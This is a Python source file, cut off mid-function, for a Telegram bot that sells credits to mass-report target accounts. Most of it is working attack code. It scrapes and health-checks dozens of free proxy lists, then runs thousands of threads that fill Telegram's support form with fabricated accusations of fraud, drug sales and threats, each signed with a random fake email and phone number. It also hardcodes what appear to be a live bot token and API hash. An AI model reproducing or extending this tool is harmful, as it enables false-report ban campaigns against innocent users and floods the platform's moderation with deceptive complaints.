import asyncio
import random
import json
import os
import time
import requests
try:
    from pyrogram import Client as PyroClient
    from pyrogram.errors import (
        PhoneNumberInvalid, PhoneCodeInvalid, PhoneCodeExpired,
        SessionPasswordNeeded, FloodWait, PhoneNumberBanned,
    )
    PYROGRAM_OK = True
except ImportError:
    PYROGRAM_OK = False
import phonenumbers
from phonenumbers import PhoneNumberFormat
from bs4 import BeautifulSoup
from threading import Thread
from re import compile
from datetime import datetime, timezone

from aiogram import Bot, Dispatcher, F
from aiogram.types import (
    Message, InlineKeyboardMarkup, InlineKeyboardButton,
    CallbackQuery, ChatMemberUpdated, WebAppInfo, ErrorEvent
)
from aiogram.filters import Command, CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.exceptions import TelegramRetryAfter, TelegramNetworkError, TelegramBadRequest, TelegramForbiddenError
# ══════════════════════════════════════════════════════════════
#  STYLED BUTTON  (passes "style" field through to Telegram API)
#  aiogram strips unknown fields by default; this subclass uses
#  extra="allow" so the style key survives serialisation.
# ══════════════════════════════════════════════════════════════

from pydantic import ConfigDict

class Btn(InlineKeyboardButton):
    """InlineKeyboardButton that forwards Telegram's style property."""
    model_config = ConfigDict(extra="allow", populate_by_name=True)

    def __init__(self, *, style: str | None = None, **kwargs):
        super().__init__(**kwargs)
        if style:
            object.__setattr__(self, "__pydantic_extra__",
                               {**(self.__pydantic_extra__ or {}), "style": style})



# ══════════════════════════════════════════════════════════════
#  CONFIG
# ══════════════════════════════════════════════════════════════

TOKEN           = "9016325707:AAHlgK92Ks0hu4Z14efJmyyJaXv4Adq2zUM"
ADMIN_IDS       = {8785465683}

# ── Owner Pyrogram credentials (users never need to provide their own) ──
OWNER_API_ID    = 37138791
OWNER_API_HASH  = "7742fe18fa79aa09dcd3451d690c2717"
DB_FILE         = "db.json"
LOG_CHANNEL_ID  = -100828282828828   # owner log channel
SUPPORT_CHANNEL = "https://t.me/CODWRITEHERE"
SUPPORT_CH_TAG  = "@CODWRITEHERE"   # for force-join check
ADMIN_USERNAME  = "@DORAA_152"
TELEGRAM_LOGO_URL = "https://upload.wikimedia.org/wikipedia/commons/thumb/8/82/Telegram_logo.svg/2048px-Telegram_logo.svg.png"

bot = Bot(token=TOKEN)
dp  = Dispatcher(storage=MemoryStorage())


@dp.error()
async def global_error_handler(event: ErrorEvent, **kwargs):
    """Catch ALL unhandled exceptions in handlers — logs them and answers pending callbacks."""
    exc = event.exception
    print(f"[ERROR] Unhandled exception: {type(exc).__name__}: {exc}")
    import traceback
    traceback.print_exc()
    try:
        upd = event.update
        cb  = getattr(upd, "callback_query", None)
        if cb:
            try:
                await cb.answer("⚠️ Kuch error aayi, dobara try karo.", show_alert=True)
            except Exception:
                pass
    except Exception:
        pass
    return True


# ══════════════════════════════════════════════════════════════
#  SMALL CAPS UNICODE HELPER
# ══════════════════════════════════════════════════════════════

_SC_MAP = str.maketrans(
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ",
    "ᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘqʀꜱᴛᴜᴠᴡxʏᴢᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘqʀꜱᴛᴜᴠᴡxʏᴢ"
)

def sc(text: str) -> str:
    """Convert text to Unicode small caps."""
    return text.translate(_SC_MAP)


# ══════════════════════════════════════════════════════════════
#  FLAT JSON DATABASE
# ══════════════════════════════════════════════════════════════

def load_db() -> dict:
    if os.path.exists(DB_FILE):
        try:
            with open(DB_FILE, "r") as f:
                return json.load(f)
        except Exception as e:
            print(f"[DB] load_db error: {e}")
            return {}
    return {}

def save_db(db: dict):
    try:
        tmp = DB_FILE + ".tmp"
        with open(tmp, "w") as f:
            json.dump(db, f, indent=2)
        os.replace(tmp, DB_FILE)
    except Exception as e:
        print(f"[DB] save_db error: {e}")

def get_db() -> dict:
    db = load_db()
    db.setdefault("settings", {
        "credits_per_report":    5,
        "credits_per_token_ban": 20,
        "referrals_required":    5,
        "force_channels":        [],
        "protected_targets":     [],
        "start_video_id":        "",
        "start_media":           {"type": "", "file_id": ""},
        "cooldown_enabled":      False,
        "cooldown_seconds":      3600,
        "daily_limit_enabled":   False,
        "daily_limit_count":     10,
        "daily_claim_enabled":   True,
        "daily_claim_credits":   3,
        "premium_users":         [],
        "proxy_sources_enabled": {"http": True, "socks4": True, "socks5": True},
        "banned_users":          [],
    })
    db["settings"].setdefault("start_video_id", "")
    db["settings"].setdefault("start_media", {"type": "", "file_id": ""})
    db["settings"].setdefault("daily_claim_enabled", True)
    db["settings"].setdefault("daily_claim_credits", 3)
    db["settings"].setdefault("premium_users", [])
    db["settings"].setdefault("protected_targets", [])
    db["settings"].setdefault("force_channels", [])
    db["settings"].setdefault("userbot_accounts", [])  # admin-added global accounts
    # per-user linked sessions stored under db["users"][uid]["linked_sessions"]
    db["settings"].setdefault("bot_locked", False)   # global bot lock
    db["settings"].setdefault("credits_per_token_ban", 20)
    db["settings"].setdefault("cooldown_enabled",    False)
    db["settings"].setdefault("cooldown_seconds",    3600)
    db["settings"].setdefault("daily_limit_enabled", False)
    db["settings"].setdefault("daily_limit_count",   10)
    db["settings"].setdefault("proxy_sources_enabled", {"http": True, "socks4": True, "socks5": True})
    db["settings"].setdefault("banned_users", [])

    # ── OWNER PROTECTIONS (always enforced, can't be removed) ──
    # Support channel always in force_join
    if SUPPORT_CH_TAG not in db["settings"]["force_channels"]:
        db["settings"]["force_channels"].append(SUPPORT_CH_TAG)
    # Admin username always in protected targets
    admin_tag = ADMIN_USERNAME.lstrip("@")
    if admin_tag not in db["settings"]["protected_targets"]:
        db["settings"]["protected_targets"].append(admin_tag)
    # ──────────────────────────────────────────────────────────

    db.setdefault("users", {})
    db.setdefault("stats", {
        "total_reports": 0,
        "total_users":   0,
    })
    db.setdefault("redeem_codes", {})   # code -> {credits, max_uses, used_by: []}
    return db

def get_user(db: dict, uid: int) -> dict:
    key = str(uid)
    if key not in db["users"]:
        db["users"][key] = {
            "id":               uid,
            "credits":          0,
            "referrals":        0,
            "referred_by":      None,
            "joined":           int(time.time()),
            "total_reports":    0,
            "unlocked":         False,
            "last_daily_claim": 0,
            "streak":           0,
            "last_login_day":   "",
            "daily_used":       0,
            "daily_reset_ts":   0,
            "last_report_ts":   0,
        }
        db["stats"]["total_users"] = len(db["users"])
    u = db["users"][key]
    u.setdefault("last_daily_claim", 0)
    u.setdefault("streak",           0)
    u.setdefault("last_login_day",   "")
    u.setdefault("daily_used",       0)
    u.setdefault("daily_reset_ts",   0)
    u.setdefault("last_report_ts",   0)
    u.setdefault("referred_users",   [])   # track which UIDs already gave this user a referral credit
    return u

def save_user(db: dict, uid: int, user: dict):
    db["users"][str(uid)] = user
    save_db(db)


# ══════════════════════════════════════════════════════════════
#  PROXY ENGINE
# ══════════════════════════════════════════════════════════════

PROXY_REGEX = compile(
    r"(?:^|\D)?(("
    r"(?:[1-9]|[1-9]\d|1\d{2}|2[0-4]\d|25[0-5])"
    r"\.(?:\d|[1-9]\d|1\d{2}|2[0-4]\d|25[0-5])"
    r"\.(?:\d|[1-9]\d|1\d{2}|2[0-4]\d|25[0-5])"
    r"\.(?:\d|[1-9]\d|1\d{2}|2[0-4]\d|25[0-5])"
    r"):(?:\d|[1-9]\d{1,3}|[1-5]\d{4}|6[0-4]\d{3}|65[0-4]\d{2}|655[0-2]\d|6553[0-5])"
    r")(?:\D|$)"
)

PROXY_SOURCES = {
    "http": [
        "http://proxysearcher.sourceforge.net/Proxy%20List.php?type=http",
        "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http",
        "https://openproxy.space/list/http",
        "https://openproxylist.xyz/http.txt",
        "https://proxyspace.pro/http.txt",
        "https://proxyspace.pro/https.txt",
        "https://raw.githubusercontent.com/almroot/proxylist/master/list.txt",
        "https://raw.githubusercontent.com/aslisk/proxyhttps/main/https.txt",
        "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/HTTP.txt",
        "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
        "https://raw.githubusercontent.com/hanwayTech/free-proxy-list/main/http.txt",
        "https://raw.githubusercontent.com/hanwayTech/free-proxy-list/main/https.txt",
        "https://raw.githubusercontent.com/hendrikbgr/Free-Proxy-Repo/master/proxy_list.txt",
        "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/http.txt",
        "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt",
        "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-https.txt",
        "https://raw.githubusercontent.com/mertguvencli/http-proxy-list/main/proxy-list/data.txt",
        "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
        "https://raw.githubusercontent.com/mmpx12/proxy-list/master/https.txt",
        "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
        "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/http.txt",
        "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/https.txt",
        "https://raw.githubusercontent.com/saisuiu/uiu/main/free.txt",
        "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/http.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/https.txt",
        "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/proxies.txt",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
        "https://raw.githubusercontent.com/yemixzy/proxy-list/main/proxy-list/data.txt",
        "https://raw.githubusercontent.com/Zaeem20/FREE_PROXY_LIST/master/http.txt",
        "https://raw.githubusercontent.com/Zaeem20/FREE_PROXY_LIST/master/https.txt",
        "https://rootjazz.com/proxies/proxies.txt",
        "https://sheesh.rip/http.txt",
        "https://spys.me/proxy.txt",
        "https://www.freeproxychecker.com/result/http_proxies.txt",
        "https://www.proxy-list.download/api/v1/get?type=http",
        "https://www.proxy-list.download/api/v1/get?type=https",
        "https://www.proxyscan.io/download?type=http",
    ],
    "socks4": [
        "http://proxysearcher.sourceforge.net/Proxy%20List.php?type=socks",
        "https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks4",
        "https://openproxy.space/list/socks4",
        "https://openproxylist.xyz/socks4.txt",
        "https://proxyspace.pro/socks4.txt",
        "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/SOCKS4.txt",
        "https://raw.githubusercontent.com/hanwayTech/free-proxy-list/main/socks4.txt",
        "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/socks4.txt",
        "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks4.txt",
        "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks4.txt",
        "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS4_RAW.txt",
        "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/socks4.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
        "https://raw.githubusercontent.com/Zaeem20/FREE_PROXY_LIST/master/socks4.txt",
        "https://spys.me/socks.txt",
        "https://www.freeproxychecker.com/result/socks4_proxies.txt",
        "https://www.proxy-list.download/api/v1/get?type=socks4",
        "https://www.proxyscan.io/download?type=socks4",
    ],
    "socks5": [
        "http://proxysearcher.sourceforge.net/Proxy%20List.php?type=socks",
        "https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks5",
        "https://openproxy.space/list/socks5",
        "https://openproxylist.xyz/socks5.txt",
        "https://proxyspace.pro/socks5.txt",
        "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/SOCKS5.txt",
        "https://raw.githubusercontent.com/hanwayTech/free-proxy-list/main/socks5.txt",
        "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
        "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/socks5.txt",
        "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks5.txt",
        "https://raw.githubusercontent.com/manuGMG/proxy-365/main/SOCKS5.txt",
        "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks5.txt",
        "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS5_RAW.txt",
        "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/socks5.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
        "https://raw.githubusercontent.com/Zaeem20/FREE_PROXY_LIST/master/socks5.txt",
        "https://spys.me/socks.txt",
        "https://www.freeproxychecker.com/result/socks5_proxies.txt",
        "https://www.proxy-list.download/api/v1/get?type=socks5",
        "https://www.proxyscan.io/download?type=socks5",
    ],
}

REPORT_MESSAGES = [
    # ── Original messages (preserved) ────────────────────────────────────────
    "{username} is scamming innocent people. Immediate action needed.",
    "Reporting {username} for illegal activity. Urgent intervention required.",
    "{username} is engaging in fraud on Telegram. Please investigate.",
    "{username} is exploiting Telegram for illegal purposes.",
    "Please investigate {username} for fraudulent behavior.",
    "{username} is perpetrating scams within the Telegram community.",
    "Urgent: {username} conducting illegal practices on Telegram.",
    "{username} is conducting unlawful activities, deceiving others.",

    # ── Additional messages ───────────────────────────────────────────────────
    "This account {username} is actively sending spam messages and promoting scams to multiple users. "
    "They have been soliciting money under false pretenses. Immediate investigation and account suspension is required.",

    "I am writing to formally report the account {username} for conducting fraudulent financial scams. "
    "This user has deceived numerous victims by impersonating legitimate businesses and stealing money. "
    "Please take urgent action to protect the Telegram community.",

    "The user {username} has been distributing malicious links and phishing content designed to steal "
    "personal information and banking credentials from unsuspecting users. This is a serious cybercrime "
    "and requires immediate account termination.",

    "I am reporting {username} for repeatedly sending unsolicited spam and promotional scam messages. "
    "This account is part of an organized network designed to defraud users. Their activities violate "
    "Telegram's Terms of Service and applicable cybercrime laws.",

    "Account {username} is being used for large-scale fraud operations on Telegram. They are impersonating "
    "legitimate cryptocurrency investment platforms and stealing funds from victims. Multiple complaints have "
    "already been filed. Please escalate this report for immediate action.",

    "I wish to formally report the account {username} for systematic harassment, threatening behavior, and "
    "distribution of illegal content. This user has been targeting multiple individuals and violating their privacy. "
    "Urgent action and account suspension is required.",

    "The account {username} has been used to spread misinformation, hate speech, and content that violates "
    "Telegram's community guidelines. This account poses a significant risk to users and must be reviewed "
    "and suspended immediately.",

    "Reporting {username} for illegal activity involving sale of prohibited substances and conducting "
    "transactions that violate both Telegram's Terms of Service and international law. This account must "
    "be deactivated without delay.",

    "The user {username} is impersonating an official Telegram representative and government authority to "
    "extort money from users. They claim users must pay fines to avoid account suspension. This is a "
    "serious impersonation fraud — please act immediately.",

    "I am reporting {username} for identity theft and impersonation. This account is pretending to be a "
    "well-known public figure to scam followers out of money. Multiple victims have reported financial losses. "
    "Please investigate and permanently ban this account.",

    "This account {username} has been sending targeted threats and coordinating harassment campaigns against "
    "innocent users. The behavior is escalating and causing real harm. Immediate suspension and investigation "
    "is urgently requested.",

    "I formally report {username} for promoting and distributing content that violates Telegram's policies "
    "on illegal activities. This account has been spreading dangerous instructions and facilitating crimes. "
    "Suspension is necessary to protect users and comply with legal obligations.",
]

sessions: dict[int, dict] = {}

def random_phone() -> str:
    while True:
        try:
            parsed = phonenumbers.parse(f"+{random.randint(1,99)}{random.randint(1000000000,9999999999)}")
            if phonenumbers.is_valid_number(parsed):
                return phonenumbers.format_number(parsed, PhoneNumberFormat.E164)
        except Exception:
            continue

def random_email() -> str:
    chars = "abcdefghijklmnopqrstuvwxyz0123456789"
    name  = "".join(random.choices(chars, k=random.randint(7, 13)))
    dom   = random.choice(["gmail.com","yahoo.com","outlook.com","hotmail.com","proton.me"])
    return f"{name}@{dom}"

# ══════════════════════════════════════════════════════════════
#  PROXY HEALTH TRACKER  (module-level singleton)
# ══════════════════════════════════════════════════════════════

import threading as _threading

class _ProxyHealthTracker:
    """
    Thread-safe tracker for proxy health state.
    States: "available" | "active" | "testing" | "failed"
    No proxy-count limits enforced anywhere in this class.
    """
    def __init__(self):
        self._lock   = _threading.Lock()
        # (proxy_str, ptype) → state
        self._states: dict[tuple, str] = {}
        # (proxy_str, ptype) → consecutive failure count
        self._fails:  dict[tuple, int] = {}
        # (proxy_str, ptype) → last-success timestamp (float)
        self._last_ok: dict[tuple, float] = {}

    def register_all(self, proxies: dict[str, list[str]]) -> None:
        """Load all fetched proxies into the tracker as 'available'."""
        with self._lock:
            for ptype, plist in proxies.items():
                for p in plist:
                    key = (p, ptype)
                    if key not in self._states:
                        self._states[key] = "available"
                        self._fails[key]  = 0

    def reset_for_session(self, proxies: dict[str, list[str]]) -> None:
        """
        Force ALL proxies in this pool to 'available' regardless of old state.
        Call this at the start of every new session so failed states from the
        previous session don't silently block a fresh blast.
        """
        with self._lock:
            for ptype, plist in proxies.items():
                for p in plist:
                    key = (p, ptype)
                    self._states[key] = "available"
                    self._fails[key]  = 0

    def mark(self, proxy: str, ptype: str, state: str) -> None:
        key = (proxy, ptype)
        with self._lock:
            self._states[key] = state
            if state == "active":
                self._fails[key]   = 0
                self._last_ok[key] = time.time()
            elif state == "failed":
                self._fails[key]   = self._fails.get(key, 0) + 1
                # auto-recover to "available" after 60 s so it gets retried
                def _recover(k=key):
                    time.sleep(60)
                    with self._lock:
                        if self._states.get(k) == "failed":
                            self._states[k] = "available"
                            self._fails[k]  = 0
                _threading.Thread(target=_recover, daemon=True).start()

    def get_available(self) -> list[tuple]:
        """Return all proxies whose state is 'available', shuffled."""
        with self._lock:
            av = [k for k, s in self._states.items() if s == "available"]
        random.shuffle(av)
        return av

    def counts(self) -> dict[str, int]:
        with self._lock:
            c = {"available": 0, "active": 0, "testing": 0, "failed": 0}
            for s in self._states.values():
                if s in c:
                    c[s] += 1
        return c

    def total(self) -> int:
        with self._lock:
            return len(self._states)

# global singleton — shared across all sessions
_proxy_health = _ProxyHealthTracker()


# ── Fast priority sources (proxyscrape API — most reliable, usually <2s) ──
_PRIORITY_SOURCES = {
    "http":   "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=5000&country=all&ssl=all&anonymity=all",
    "socks4": "https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks4&timeout=5000&country=all",
    "socks5": "https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks5&timeout=5000&country=all",
}

def _fetch_one_source(args):
    """Fetch proxies from a single source. Returns (ptype, [ip:port, ...]).
    Retries once on failure for better reliability on slow networks."""
    ptype, src = args
    for _ in range(2):
        try:
            r = requests.get(src, timeout=8, headers={"User-Agent": "Mozilla/5.0"})
            found = [m.group(1) for m in PROXY_REGEX.finditer(r.text)]
            if found:
                return ptype, found
        except Exception:
            pass
    return ptype, []


def fetch_proxies(enabled: dict[str, bool] | None = None) -> dict[str, list[str]]:
    """
    Two-phase proxy fetch — no count limits applied anywhere.
      Phase 1 — proxyscrape API (~2-4 s, very reliable).
      Phase 2 — all bulk GitHub/other sources in parallel (max 60 workers, 15 s wall).
    All results are registered into _proxy_health tracker automatically.
    """
    import concurrent.futures
    if enabled is None:
        enabled = {"http": True, "socks4": True, "socks5": True}

    out: dict[str, list[str]] = {"http": [], "socks4": [], "socks5": []}

    # ── Phase 1: priority fast-fetch ───────────────────────────────────────
    for ptype, src in _PRIORITY_SOURCES.items():
        if not enabled.get(ptype, True):
            continue
        try:
            r = requests.get(src, timeout=6, headers={"User-Agent": "Mozilla/5.0"})
            found = [m.group(1) for m in PROXY_REGEX.finditer(r.text)]
            out[ptype].extend(found)
        except Exception:
            pass

    priority_total = sum(len(v) for v in out.values())

    # ── Phase 2: bulk parallel fetch (always runs unless phase 1 gave 500+) ─
    if priority_total < 500:
        tasks = []
        for ptype, sources in PROXY_SOURCES.items():
            if not enabled.get(ptype, True):
                continue
            for src in sources:
                tasks.append((ptype, src))

        if tasks:
            with concurrent.futures.ThreadPoolExecutor(max_workers=60) as executor:
                futures = {executor.submit(_fetch_one_source, t): t for t in tasks}
                try:
                    for future in concurrent.futures.as_completed(futures, timeout=15):
                        try:
                            ptype, found = future.result()
                            out[ptype].extend(found)
                        except Exception:
                            pass
                except concurrent.futures.TimeoutError:
                    pass  # take whatever landed

    # deduplicate — no limit on count
    for k in out:
        out[k] = list(dict.fromkeys(out[k]))

    # register everything into health tracker
    _proxy_health.register_all(out)

    total = sum(len(v) for v in out.values())
    print(f"[ProxyFetch] Loaded {total} proxies  "
          f"(http={len(out['http'])} socks4={len(out['socks4'])} socks5={len(out['socks5'])})")
    return out


def _check_proxy_health(proxy: str, ptype: str, timeout: int = 5) -> bool:
    """
    Quick health-check: can this proxy reach telegram.org?
    Returns True = healthy, False = dead.
    Marks proxy state in _proxy_health accordingly.
    """
    _proxy_health.mark(proxy, ptype, "testing")
    try:
        r = requests.get(
            "https://telegram.org",
            proxies={ptype: f"{ptype}://{proxy}"},
            timeout=timeout,
            headers={"User-Agent": "Mozilla/5.0"},
        )
        if r.status_code < 500:
            _proxy_health.mark(proxy, ptype, "available")
            return True
    except Exception:
        pass
    _proxy_health.mark(proxy, ptype, "failed")
    return False


def _health_check_batch(pool: list[tuple], max_workers: int = 200) -> list[tuple]:
    """
    Concurrently health-check every proxy in pool.
    Returns only the healthy ones. No count limits.
    """
    import concurrent.futures
    if not pool:
        return []
    healthy: list[tuple] = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=min(max_workers, len(pool))) as ex:
        fmap = {ex.submit(_check_proxy_health, p, t): (p, t) for p, t in pool}
        try:
            for fut in concurrent.futures.as_completed(fmap, timeout=12):
                p, t = fmap[fut]
                try:
                    if fut.result():
                        healthy.append((p, t))
                except Exception:
                    pass
        except concurrent.futures.TimeoutError:
            pass
    return healthy


# Returns: "ok" | "fail" | "overloaded"
def do_report(proxy: str, proxy_type: str, username: str) -> str:
    """
    Web-based report via telegram.org/support.
    Auto-switches away from this proxy on any connection failure —
    caller should mark it failed and pick next available.
    """
    url = "https://telegram.org/support"
    proxies_dict = {"http": f"{proxy_type}://{proxy}",
                    "https": f"{proxy_type}://{proxy}"}

    _target_str = username
    if username.startswith("-100"):
        _target_str = f"t.me/c/{username[4:]}"
    elif username.lstrip("-").isdigit() and username.startswith("-"):
        _target_str = f"Group ID: {username}"

    _msg = random.choice(REPORT_MESSAGES).replace("{username}", _target_str)

    try:
        _proxy_health.mark(proxy, proxy_type, "active")
        r = requests.get(url, proxies=proxies_dict, timeout=6,
                         headers={"User-Agent": "Mozilla/5.0"})
        soup = BeautifulSoup(r.text, "html.parser")
        form = soup.find("form", action="/support")
        if not form:
            _proxy_health.mark(proxy, proxy_type, "failed")
            return "fail"

        data: dict = {}
        for inp in form.find_all(["input", "textarea"]):
            n = inp.get("name")
            if not n:
                continue
            if inp.get("id") == "support_problem":
                data[n] = _msg
            elif inp.get("id") == "support_email":
                data[n] = random_email()
            elif inp.get("id") == "support_phone":
                data[n] = random_phone()
            else:
                data[n] = inp.get("value", "")

        resp = requests.post(url, data=data, cookies=r.cookies, timeout=6,
                             proxies=proxies_dict,
                             headers={"User-Agent": "Mozilla/5.0"})
        if resp.status_code == 200:
            _proxy_health.mark(proxy, proxy_type, "available")
            return "ok"
        _proxy_health.mark(proxy, proxy_type, "failed")
        return "fail"

    except (requests.exceptions.Timeout,
            requests.exceptions.ProxyError,
            requests.exceptions.SSLError,
            requests.exceptions.ConnectionError):
        # auto-switch: mark failed so next pick skips it
        _proxy_health.mark(proxy, proxy_type, "failed")
        return "overloaded"
    except Exception:
        _proxy_health.mark(proxy, proxy_type, "failed")
        return "fail"


def _blast_worker(user_id: int, username: str, proxy: str, ptype: str):
    """
    Single-proxy continuous blast worker.
    Runs until session stops, credits run out, or proxy stays dead too long.
    Auto-switches: on failure it waits for the proxy to recover (60 s),
    then exits so the orchestrator can spawn a fresh worker on a live proxy.
    """
    s = sessions.get(user_id)
    if not s:
        return

    consecutive_fail = 0
    MAX_FAIL = 5  # give up on THIS proxy after 5 straight fails → let it recover

    while s.get("running") and consecutive_fail < MAX_FAIL:
        # credits check
        db   = get_db()
        cpr  = db["settings"]["credits_per_report"]
        user = get_user(db, user_id)
        if user["credits"] < cpr and user_id not in ADMIN_IDS:
            s["running"]        = False
            s["stopped_reason"] = "no_credits"
            return

        result = do_report(proxy, ptype, username)

        if result == "ok":
            s["success"] = s.get("success", 0) + 1
            consecutive_fail = 0
            if user_id not in ADMIN_IDS:
                user["credits"]       -= cpr
                user["total_reports"] += 1
                db["stats"]["total_reports"] = db["stats"].get("total_reports", 0) + 1
                save_user(db, user_id, user)

        elif result == "overloaded":
            # timeout/slow proxy — counted separately, NOT added to failed
            s["overloaded"] = s.get("overloaded", 0) + 1
            consecutive_fail += 1
            # brief back-off before retry
            time.sleep(0.5)

        else:  # "fail"
            s["failed"] = s.get("failed", 0) + 1
            consecutive_fail += 1
            time.sleep(0.2)

    # proxy exhausted — mark failed (already done in do_report) and exit


def report_worker(user_id: int, username: str, proxies: dict[str, list[str]]):
    """
    BLAST-MODE ORCHESTRATOR:
    1. Registers all proxies into the health tracker.
    2. Launches one _blast_worker thread PER proxy simultaneously — no count limit.
    3. Monitors health; when available proxies recover, relaunches workers on them.
    4. Stops cleanly when session["running"] is False or credits hit 0.
    """
    import concurrent.futures

    s = sessions.get(user_id)
    if not s:
        return

    # ── Reset ALL proxies to 'available' for this fresh session ──────────────
    # Critical: old "failed" states from the previous session would silently
    # skip every proxy and make the blast appear stuck. Always reset first.
    _proxy_health.reset_for_session(proxies)

    pool_flat = [(p, t) for t, pl in proxies.items() for p in pl]
    if not pool_flat:
        print(f"[BlastMode] uid={user_id} — proxy pool empty, skipping blast workers")
        return

    print(f"[BlastMode] uid={user_id} launching {len(pool_flat)} proxy workers simultaneously")

    launched: set[tuple] = set()

    # max_workers must be >= pool size so every proxy gets a thread immediately.
    # Previous cap of 1000 left 200+ proxies queued when pool > 1000.
    with concurrent.futures.ThreadPoolExecutor(max_workers=min(len(pool_flat) + 50, 2000)) as executor:
        # initial blast — one thread per proxy
        for proxy, ptype in pool_flat:
            if s.get("running"):
                executor.submit(_blast_worker, user_id, username, proxy, ptype)
                launched.add((proxy, ptype))

        # monitor loop — recover and relaunch proxies that came back healthy
        while s.get("running"):
            time.sleep(5)
            # check credits
            db   = get_db()
            cpr  = db["settings"]["credits_per_report"]
            user = get_user(db, user_id)
            if user["credits"] < cpr and user_id not in ADMIN_IDS:
                s["running"]        = False
                s["stopped_reason"] = "no_credits"
                break

            # relaunch recovered proxies
            available = _proxy_health.get_available()
            for proxy, ptype in available:
                if (proxy, ptype) not in launched and s.get("running"):
                    executor.submit(_blast_worker, user_id, username, proxy, ptype)
                    launched.add((proxy, ptype))

            # log health status
            c = _proxy_health.counts()
            print(f"[ProxyHealth] uid={user_id} "
                  f"active={c['active']} available={c['available']} "
                  f"testing={c['testing']} failed={c['failed']}")


# ══════════════════════════════════════════════════════════════
#  PROTECTED TARGET CHECK
# ══════════════════════════════════════════════════════════════

def is_numeric_id(target: str) -> bool:
    """Return True if target looks like a Telegram numeric ID (all digits, optionally leading -)."""
    return target.lstrip("-").isdigit()


def fmt_target(target: str) -> str:
    """Format target for display - add @ prefix only for usernames, not numeric IDs."""
    return target if is_numeric_id(target) else f"@{target}"


def is_protected(target: str, protected_list: list) -> bool:
    """
    Check if a target (username, ID, link) is in the protected list.
    Normalizes both sides for comparison.
    """
    target_clean = target.lower().lstrip("@").strip()
    for entry in protected_list:
        entry_clean = str(entry).lower().lstrip("@").strip()
        # strip t.me/ links too
        for prefix in ["t.me/", "https://t.me/", "http://t.me/"]:
            if entry_clean.startswith(prefix):
                entry_clean = entry_clean[len(prefix):]
            if target_clean.startswith(prefix):
                target_clean = target_clean[len(prefix):]
        if target_clean == entry_clean:
            return True
    return False


def is_banned(uid: int, db: dict) -> bool:
    return uid in db["settings"].get("banned_users", [])

def is_premium(uid: int, db: dict) -> bool:
    return uid in db["settings"].get("premium_users", []) or uid in ADMIN_IDS

# ══════════════════════════════════════════════════════════════
#  DAILY BONUS HELPERS
# ══════════════════════════════════════════════════════════════

def can_claim_daily(user: dict, db: dict | None = None) -> bool:
    if db is not None and not db["settings"].get("daily_claim_enabled", True):
        return False
    return (int(time.time()) - user.get("last_daily_claim", 0)) >= 86400

def claim_daily(user: dict, db: dict | None = None) -> tuple[int, int]:
    """Returns (credits_added, new_streak). Premium users get daily_claim_credits base (default 3)."""
    now      = int(time.time())
    today    = datetime.fromtimestamp(now, tz=timezone.utc).strftime("%Y-%m-%d")
    last_day = user.get("last_login_day", "")
    yesterday = datetime.fromtimestamp(now - 86400, tz=timezone.utc).strftime("%Y-%m-%d")

    if last_day == yesterday:
        user["streak"] = user.get("streak", 0) + 1
    elif last_day != today:
        user["streak"] = 1

    streak = user.get("streak", 1)
    bonus  = 0
    if streak > 0 and streak % 7 == 0:
        bonus = 5   # 7-day streak bonus

    # base credits: premium = daily_claim_credits (default 3), normal = 1
    base = 1
    if db is not None and is_premium(user["id"], db):
        base = db["settings"].get("daily_claim_credits", 3)

    added = base + bonus
    user["credits"]          += added
    user["last_daily_claim"]  = now
    user["last_login_day"]    = today
    return added, streak

# ══════════════════════════════════════════════════════════════
#  FORCE JOIN CHECK
# ══════════════════════════════════════════════════════════════

async def check_force_join(uid: int) -> list[str]:
    db       = get_db()
    channels = db["settings"].get("force_channels", [])
    not_joined = []
    for ch in channels:
        try:
            member = await bot.get_chat_member(ch, uid)
            if member.status in ("left", "kicked"):
                not_joined.append(ch)
        except Exception:
